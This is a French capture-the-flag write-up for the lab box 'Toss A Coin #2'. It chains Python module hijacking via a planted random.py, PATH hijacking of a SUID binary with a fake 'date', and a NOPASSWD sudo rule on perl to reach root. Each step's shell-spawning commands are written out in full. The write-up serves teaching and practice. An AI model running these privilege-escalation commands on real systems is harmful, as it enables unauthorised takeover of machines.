> ![Toss a coin](/screenshots/toss_a_coin_2/toss_a_coin_2.png)
# Challenge Toss A Coin #2


**Difficulté :** Easy
**Catégorie :** FUZZ
**Objectif :** récupérer `root.txt`
**Point de départ :** accès SSH en tant que `jaskier` (obtenu dans [Toss A Coin #1](/fuzz/toss_a_coin.md))

## Techniques utilisées

- Énumération locale (sudo, binaires SUID)
- Détournement de module Python (Python Module Hijacking)
- Détournement de la variable d'environnement `PATH` (PATH Hijacking)
- Élévation de privilèges via une règle `sudo` mal configurée   (interpréteur Perl)

## Outils utilisés

- sudo -l - énumération des droits sudo
- strings - extraction de chaînes de caractères d'un binaire
- python3 (vecteur de l'exploitation, module détourné)
- perl (interpréteur détourné pour l'élévation finale)

## Étapes réalisées

### 1. Énumération des droits sudo de `jaskier`

```bash
sudo -l
```

**Résultat :**

```text
User jaskier may run the following commands on the_continent:
    (yen) /usr/bin/python3 /home/jaskier/toss-a-coin.py
```

Cette règle indique que `jaskier` est autorisé à exécuter le script Python `toss-a-coin.py` en usurpant l'identité de l'utilisateur `yen`, sans avoir besoin du mot de passe.

### 2. Exploitation via Python Module Hijacking (vers l'utilisateur `yen`)

En lisant le contenu du script `/home/jaskier/toss-a-coin.py` :
Il importe le module natif `random`. 
Puisque ce script est exécuté depuis le répertoire `/home/jaskier` (sur lequel
l'utilisateur courant a les droits d'écriture), il est possible de créer un fichier nommé `random.py` localement. 
Ce faux fichier sera chargé par Python en priorité par rapport au module standard du système.

```bash
cat > /home/jaskier/random.py <<'EOF'
import os
os.system("/bin/bash")
EOF
```

- `cat > /home/jaskier/random.py <<'EOF' ... EOF` : crée un faux module `random.py` dans le même répertoire que le script autorisé, contenant du code qui lance un shell dès son import.

En lançant l'exécution du script avec `sudo -u yen`, ce faux module est chargé et un shell est obtenu sous l'identité de `yen`.

### 3. Exploitation via PATH Hijacking (vers l'utilisateur `geralt`)

Une fois connecté sur le compte de `yen`, l'inspection de son répertoire révèle un binaire nommé `portal` qui possède des permissions SUID spéciales. L'extraction des chaînes de caractères de cet exécutable (avec la commande `strings`) montre qu'il fait appel à la commande système `date` sans spécifier son chemin absolu (`/usr/bin/date`).

Le système d'exploitation va donc chercher ce programme en parcourant les dossiers listés dans la variable d'environnement `$PATH`.

```bash
mkdir -p /tmp/fakebin
cat > /tmp/fakebin/date <<'EOF'
#!/bin/bash
exec /bin/bash -p
EOF
chmod +x /tmp/fakebin/date

export PATH=/tmp/fakebin:$PATH
```

- `mkdir -p /tmp/fakebin` : crée un dossier contrôlé destiné à accueillir un faux exécutable.
- Le faux script `date` créé exécute directement un shell privilégié (`bash -p`) au lieu d'afficher la date.
- `chmod +x /tmp/fakebin/date` : rend ce faux programme exécutable.
- `export PATH=/tmp/fakebin:$PATH` : place ce dossier en tête de la variable `PATH`, pour qu'il soit consulté en priorité par rapport aux dossiers systèmes habituels.

En exécutant `/home/yen/portal`, Linux trouve le faux programme `date` en premier et l'exécute, ce qui octroie un shell avec les privilèges de  l'utilisateur `geralt`.

### 4. Élévation finale (vers root)

Sur le compte de `geralt`, une vérification des permissions sudo révèle une nouvelle règle critique :

```text
geralt ALL = (root) NOPASSWD: /usr/bin/perl
```

Cette configuration autorise `geralt` à exécuter l'interpréteur Perl en tant que `root`, sans fournir de mot de passe. Le langage Perl permettant nativement d'interagir avec le système, l'élévation finale est très rapide.

```bash
sudo /usr/bin/perl -e 'exec "/bin/bash";'
```

- `perl -e 'exec "/bin/bash";'` : exécute une seule ligne de code Perl qui remplace le processus courant par un shell bash, hérité avec les privilèges de `root` accordés par la règle sudo.

Le shell `root` obtenu permet finalement de lire le fichier `/root/root.txt` et de récupérer le flag.

## Chaîne complète d'exploitation

```text
Authentification SSH réussie avec le compte jaskier.
 ↓
Exécution d'un script via sudo vers le compte yen.
 ↓
Détournement de bibliothèque (Python Module Hijacking) avec un faux fichier random.py.
 ↓
Énumération et exécution du binaire SUID portal.
 ↓
Détournement de variable d'environnement (PATH Hijacking) via un faux exécutable date pour devenir geralt.
 ↓
Abus de la permission sudo NOPASSWD sur le binaire /usr/bin/perl pour devenir superutilisateur.
 ↓
Lecture du flag root.
```


root.txt : {EPI-masked-flag}
> ![Flag](/screenshots/toss_a_coin_2/flag_toss_a_coin_2.png)

## Conclusion

L'accès `root` a été obtenu par un enchaînement de trois détournements :
- une règle sudo exécutant un script Python depuis un répertoire inscriptible a permis de substituer un module (`random.py`) et de pivoter vers `yen` ;
- un binaire SUID appelant une commande système sans chemin absolu a permis, via un détournement de la variable `PATH`, de pivoter vers `geralt` ;
- une règle sudo autorisant l'exécution de l'interpréteur Perl sans mot de passe a permis un accès direct à `root`, Perl permettant nativement l'exécution de commandes système. Cette chaîne montre comment des mauvaises pratiques peuvent mener à des grosses failles.